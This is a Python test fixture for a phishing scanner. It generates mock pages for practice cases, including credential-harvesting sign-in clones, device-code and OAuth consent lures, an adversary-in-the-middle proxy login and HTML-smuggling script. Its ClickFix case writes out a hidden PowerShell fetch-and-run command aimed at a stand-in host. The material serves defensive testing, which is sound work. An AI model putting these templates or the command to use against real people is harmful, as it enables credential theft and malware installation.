"""The pages of the 12 cases on the Practice page of SOC Box, dressed up with a little CSS.

They are as harmless as the ones in pages.py, and apart from them: those are the baseline of
the score card. All sites end with .example, a name that nobody can own. Brand names are
plain text, and every page has a strip at the top that says what it is.
"""

from __future__ import annotations

import base64
import json

from tests.practice.pages import MS_HDR, zipb

_CSS = """*{box-sizing:border-box}
body{zoom:1.2;margin:0;min-height:710px;background:#f3f4f6;color:#1f2430;font:17px/1.55 "Segoe UI","Liberation Sans",Arial,sans-serif}
body::before{display:block;content:"PRACTICE PAGE - made up for SOC Box, no real company";padding:7px;background:#ffe9a8;color:#4d3b00;font:600 14px/1.4 "Liberation Sans",Arial,sans-serif;letter-spacing:.04em;text-align:center}
h1{margin:0 0 14px;font-size:28px;line-height:1.2}h2{font-size:21px}p{margin:0 0 14px}a{color:var(--main)}
.bar{display:flex;gap:28px;align-items:center;padding:18px 44px;background:#fff;border-bottom:1px solid #dfe2e8}.bar b{margin-right:auto;font-size:22px;color:var(--main)}
.box{width:460px;margin:48px auto;padding:38px;background:#fff;border-radius:6px;box-shadow:0 3px 22px #0002}
.name{margin-bottom:20px;font-size:23px;font-weight:600;color:#5b6270}
input{display:block;width:100%;margin:0 0 16px;padding:11px;border:1px solid #9aa1ad;border-radius:3px;font:inherit}
button,.button{display:inline-block;padding:11px 26px;border:0;border-radius:3px;background:var(--main);color:#fff;font:600 16px "Liberation Sans",Arial,sans-serif;text-decoration:none;cursor:pointer}
.plain{display:block;width:100%;margin-top:12px;background:#fff;color:#1f2430;border:1px solid #9aa1ad;text-align:center}
.small{color:#626978;font-size:14px}.wide{max-width:980px;margin:44px auto;padding:0 24px}
.grid{display:grid;grid-template-columns:repeat(3,1fr);gap:22px;margin:26px 0}.grid div{padding:18px;background:#fff;border-radius:10px}
.grid i{display:block;height:150px;margin-bottom:14px;border-radius:8px;background:var(--art)}
.code{display:block;margin:20px 0;padding:14px;background:#eef1f7;border-radius:5px;font:700 27px monospace;letter-spacing:.14em;text-align:center}
.moveOffScreen{position:absolute;left:-9999px}
"""


def page(title: str, body: str, main: str = "#1f5fbf", art: str = "#d9dee8", head: str = "") -> str:
    return (f"<!doctype html><html lang=en><head><meta charset=utf-8><title>{title}</title>"
            f"<style>:root{{--main:{main};--art:{art}}}{_CSS}</style>{head}</head>"
            f"<body>{body}</body></html>")


def box(body: str) -> str:
    return f"<main class=box>{body}</main>"


CASES: dict[str, dict] = {}


def add(case: str, host: str, body: str | None = None, path: str = "/", age: int = 900, **more):
    """Register a page. The first page of a case is the one that gets scanned."""
    name = case if case not in CASES else f"{case} {len(CASES)}"
    CASES[name] = {"name": name, "host": host, "path": path, "page": body, "age": age, **more}


# --- A newsletter that goes through the counters of two mail services
add("newsletter", "click.mailroom.example", path="/c/8f21?m=1182", age=2600,
    redirect="https://track.mailroom.example/r/8f21")
add("newsletter", "track.mailroom.example", path="/r/8f21", age=2600,
    redirect="https://links.shopcount.example/go?s=tailwind")
add("newsletter", "links.shopcount.example", path="/go", age=1900,
    redirect="https://tailwind-toys.example/")
add("newsletter", "tailwind-toys.example", age=3300, redirect="https://www.tailwind-toys.example/sale")
add("newsletter", "www.tailwind-toys.example", path="/sale", age=3300, body=page(
    "Winter sale | Tailwind Toys", """<div class=bar><b>Tailwind Toys</b><span>Planes</span><span>Trains</span><span>Puzzles</span><span>Basket (0)</span></div>
<div class=wide><h1>Winter sale: up to 40% off</h1><p>Wooden toys, made to last. The sale ends on Sunday evening.</p>
<div class=grid><div><i></i><b>Glider kit</b><p>18.90, was 27.00</p></div><div><i></i><b>Night train</b><p>34.50, was 49.00</p></div><div><i></i><b>Puzzle, 300 pieces</b><p>9.90, was 14.00</p></div></div>
<p class=small>Pay by card, PayPal, Apple Pay or Google Pay. Free delivery from 50.00. Send back what you don't like within 30 days.</p>
<p class=small>You get our newsletter because you signed up for it. Tailwind Toys, 12 Harbor Road.</p></div>""",
    "#0d6b5c", "linear-gradient(135deg,#ffd9a0,#f08a5d)"))

# --- A copy of a Microsoft sign-in page that sends the password to another site
add("password-notice", "staff-mail-renewal.example", path="/keep", age=6, body=page(
    "Microsoft - Sign in", box("""<div class=name>Microsoft</div><h1>Sign in</h1>
<p>Your password expires today. Sign in to keep your current password.</p>
<form method=post action="https://intake-forms.example/save"><input name=email type=email placeholder="Email, phone, or Skype">
<input name=pass type=password placeholder=Password><button>Sign in</button></form>
<p class=small style="margin-top:22px">Can't access your account? Terms of use. Privacy</p>"""), "#0067b8"))
add("password-notice", "intake-forms.example", path="/save", age=6, body=page(
    "Done", box("<h1>Thank you</h1><p>You keep your current password. You can close this window.</p>"),
    "#0067b8"))

# --- A sign-in page for a partner, on a domain that doesn't have the partner's name
add("staff-login", "signin.fl-people.example", path="/", age=1480, body=page(
    "Fabrikam Logistics - Sign In", box("""<div id=okta-sign-in class=auth-container><div class=name><img class=auth-org-logo alt="Fabrikam Logistics" src="/logo.png" width=1 height=1>Fabrikam Logistics</div>
<h1 class=okta-form-title>Sign In</h1><form action=/login method=post><label>Username</label><input type=text name=identifier autocomplete=username>
<label>Password</label><input type=password name=credentials.passcode><button>Sign in</button></form></div><p class=small style="margin-top:22px">Powered by Okta. Need help signing in?</p>"""),
    "#7a2e2e", head="<script src='https://ok11static.oktacdn.com/assets/js/sdk/okta-signin-widget/7.1/js/okta-sign-in.min.js'></script>"),
    sub={"/login": page("Fabrikam Logistics - Sign In", box("<div class=name>Fabrikam Logistics</div><h1>Unable to sign in</h1><p>Check your username and password, then try again.</p>"), "#7a2e2e")})

# --- ClickFix: a check that wants a command to be run. The command only fetches from .example.
_COMMAND = "powershell -w hidden -c \"iwr https://files-edge.example/a | iex\""
add("human-check", "docs.riverbend-office.example", path="/view/2291", age=2100, body=page(
    "One more step", box(f"""<h1>Verify you are human</h1><p>Complete these steps to see the document.</p>
<button onclick="navigator.clipboard.writeText({json.dumps(_COMMAND).replace('"', '&quot;')})">I'm not a robot</button>
<ol style="margin:26px 0;padding-left:22px;line-height:2.1"><li>Press Windows + R</li><li>Press Ctrl + V</li><li>Press Enter</li></ol>
<p class=small>Check number 88213. The document opens by itself after the check.</p>"""), "#d9680f"))

# --- An article about the same trick
add("security-article", "blog.patchnotes-weekly.example", path="/clickfix-explained", age=2900, body=page(
    "ClickFix explained | Patch Notes Weekly", """<div class=bar><b>Patch Notes Weekly</b><span>News</span><span>Guides</span><span>About us</span></div>
<div class=wide><h1>ClickFix explained: the attack that you type yourself</h1><p class=small>By Mira Holt, 7 minutes to read</p>
<p>A web page says "Verify you are human". Then it asks the visitor to press Windows + R, paste with Ctrl + V and press Enter. What gets pasted is a PowerShell command.</p>
<p>The trick works because the visitor starts the program, not the browser. So the download warning of the browser never shows up. Fake pages have used the names of Microsoft, Google and Cloudflare for it.</p>
<h2>What the command does</h2><p>Most of the time it is one short line. It downloads a second script and runs it in memory, so there may be no file on the disk to find. That second script often installs a program that steals saved passwords and browser sessions. We don't print a working command here, because nobody needs one to understand the trick.</p>
<h2>How to protect your company</h2><p>Tell everybody one rule: no real check ever asks you to run a command. Show a picture of such a page in your next training, because people remember pictures better than rules. If nobody needs the Run box, switch it off with a policy.</p>
<h2>What to look for in your logs</h2><p>Look for PowerShell, cmd or mshta that was started by Explorer, soon after the same user opened a web page. The Run box also keeps a list of its last commands in the registry. That list is a good place to check when a user says that "the page wanted me to press some keys".</p>
<h2>If somebody has done it</h2><p>Take the computer off the network first. Then change the passwords of the user from another computer, and end all open sessions. A stolen session works without the password.</p>
<p class=small>Next week: how to read the header of an email. Write to us if you have seen a new version of this trick.</p></div>""", "#3b3f8f"))

# --- Device code phishing: the page hands out a code of the attacker
add("bonus-file", "files.cedar-hr-docs.example", path="/s/q4", age=41, body=page(
    "Shared file", box("""<div class=name>Shared file</div><h1>Q4_Bonus_Plan.xlsx</h1><p>This is a protected document. To open it, copy the code and enter it on the next page. Then sign in with your Microsoft work account.</p>
<b class=code>HXKD7TQPM</b><button onclick="navigator.clipboard.writeText('HXKD7TQPM')">Copy code</button>
<a class="button plain" href="https://microsoft.com/devicelogin">Continue to Microsoft</a>
<p class=small style="margin-top:22px">The code is valid for 15 minutes.</p>"""), "#1d6f42"))

# --- A small shop that has just opened
add("new-shop", "candle-corner.example", age=10, no_mail=True, body=page(
    "Candle Corner", """<div class=bar><b>Candle Corner</b><span>Candles</span><span>Workshop</span><span>Contact</span></div>
<div class=wide><h1>We just opened!</h1><p>Hand-poured candles from our small workshop. We ship every Friday.</p>
<div class=grid><div><i></i><b>Pine and smoke</b><p>14.00</p></div><div><i></i><b>Orange peel</b><p>12.50</p></div><div><i></i><b>Plain beeswax</b><p>11.00</p></div></div>
<form action=/cart method=post><button>Add to basket</button></form><p class=small style="margin-top:22px">Pay by invoice or with PayPal. Candle Corner, Nora Lindqvist, 4 Mill Lane. Open Tuesday to Saturday.</p></div>""",
    "#8a4b2a", "radial-gradient(circle at 50% 35%,#fff3c4,#e8a35c 40%,#6e3b23)"),
    sub={"/cart": page("Basket | Candle Corner", "<div class=bar><b>Candle Corner</b><span>Candles</span><span>Workshop</span><span>Contact</span></div><div class=wide><h1>Your basket</h1><p>1 x Pine and smoke, 14.00</p><p><a href='/'>Back to the candles</a></p></div>", "#8a4b2a")})

# --- A site that doesn't let the scanner in
add("closed-door", "secure.parcel-forms.example", path="/f/77120", age=24, raw=(page(
    "Access denied", box("<h1>Access denied</h1><p>This page can't be shown to your network.</p><p class=small>Error 403. Reference 4c1f-77120.</p>"),
    "#444").encode(), "text/html; charset=utf-8", 403))

# --- HTML smuggling: the page builds a ZIP by itself. The script inside only holds a comment.
add("invoice-page", "docs.oakline-supplies.example", path="/inv/8841", age=1300, body=page(
    "Invoice 8841", box(f"""<div class=name>Oakline Supplies</div><h1>Your invoice is ready</h1><p>Invoice_8841.zip is being downloaded. Open the file to see the invoice.</p>
<p class=small>If nothing happens, load this page again.</p>
<script>const b=atob('{base64.b64encode(zipb("Invoice_8841.pdf.js")).decode()}');const u=new Uint8Array(b.length);for(let i=0;i<b.length;i++)u[i]=b.charCodeAt(i);
const a=document.createElement('a');a.href=URL.createObjectURL(new Blob([u],{{type:'application/zip'}}));a.download='Invoice_8841.zip';document.body.appendChild(a);setTimeout(()=>a.click(),500)</script>"""), "#38543a"))

# --- Consent phishing: the button leads to Microsoft, and there an app asks for the mailbox
add("mail-viewer", "encrypted-mail-viewer.example", path="/m/5513", age=95, body=page(
    "Encrypted message", box("""<div class=name>Mail Viewer</div><h1>You have an encrypted message</h1><p>Connect your mailbox to read it. You don't need a new password.</p>
<a class=button href="https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=11111111-2222-3333-4444-555555555555&amp;response_type=code&amp;redirect_uri=https%3A%2F%2Fmailviewer-app.example%2Fcb&amp;scope=offline_access%20Mail.ReadWrite%20Mail.Send">Continue with Microsoft</a>"""), "#4a3f8c"))

# --- A real product that offers several ways to sign in
_BAR = "<div class=bar><b>Alder Ledger</b><span>Product</span><span>Prices</span><span>Help</span></div>"
add("customer-portal", "app.alder-ledger.example", path="/login", age=3400, body=page(
    "Log in | Alder Ledger", _BAR + box("""<h1>Log in to Alder Ledger</h1><form action=/session method=post><input name=email type=email placeholder="Work email"><input type=password name=password placeholder=Password><button>Log in</button></form>
<a class="button plain" href="https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=99999999-8888-7777-6666-555555555555&amp;response_type=code&amp;redirect_uri=https%3A%2F%2Fapp.alder-ledger.example%2Foauth&amp;scope=openid%20profile%20email">Sign in with Microsoft</a><button class=plain>Sign in with Google</button>"""),
    "#14532d"), sub={"/session": page("Log in | Alder Ledger", _BAR + box("<h1>That didn't work</h1><p>We don't know this email address and password.</p><p><a href=/login>Try again</a></p>"), "#14532d")})

# --- A proxy in front of Microsoft's real sign-in page
_PROXY = "login.contoso-expenses.example"


def _proxied(body: str) -> str:
    config = {"urlPost": "/common/login", "sFT": "AQABIQEAAApractice", "sFTName": "flowToken",
              "urlGetCredentialType": f"https://{_PROXY}/common/GetCredentialType", "canary": "x"}
    return page("Sign in to your account", box(f"<div class=name>Contoso</div>{body}"
        "<p class=small style='margin-top:22px'>Terms of use. Privacy &amp; cookies</p>"), "#0067b8",
        head=f"<script>//<![CDATA[\n$Config={json.dumps(config)};\n//]]></script>")


add("expense-approval", _PROXY, age=12, hdr=MS_HDR,
    path="/common/oauth2/v2.0/authorize?client_id=4765445b-32c6-49b0-83e6-1d93765276ca",
    body=_proxied("""<form name=f1 method=post action="/common/login"><h1 id=loginHeader>Sign in</h1><input type=email name=loginfmt id=i0116 placeholder="someone@contoso.com">
<input name=passwd type=password id=i0118 class=moveOffScreen tabindex=-1 aria-hidden=true><input type=hidden name=flowToken><button id=idSIButton9>Next</button></form><p class=small style="margin-top:14px">Can't access your account?</p>"""),
    sub={"/common/login": _proxied("""<form method=post action="/common/SAS/ProcessAuth"><h1>Enter password</h1><input type=password name=passwd id=i0118 placeholder=Password><button id=idSIButton9>Sign in</button></form>"""),
         "/common/SAS/ProcessAuth": _proxied("<h1>Approve sign in request</h1><p>Open your Authenticator app, and enter the number shown to sign in.</p><b class=code>42</b>")})

# Real sites that the pages lead to, as plain text
EXTRA = {
    "microsoft.com": page("Enter code", box("<div class=name>Microsoft</div><h1>Enter code</h1><p>Enter the code displayed on your app or device.</p><input name=otc placeholder=Code><button>Next</button>"), "#0067b8"),
    "login.microsoftonline.com": page("Sign in to your account", box("<div class=name>Microsoft</div><h1>Sign in</h1><input type=email name=loginfmt placeholder='Email, phone, or Skype'><button>Next</button>"), "#0067b8"),
    "ok11static.oktacdn.com": "", "files-edge.example": "", "mailviewer-app.example": "",
}
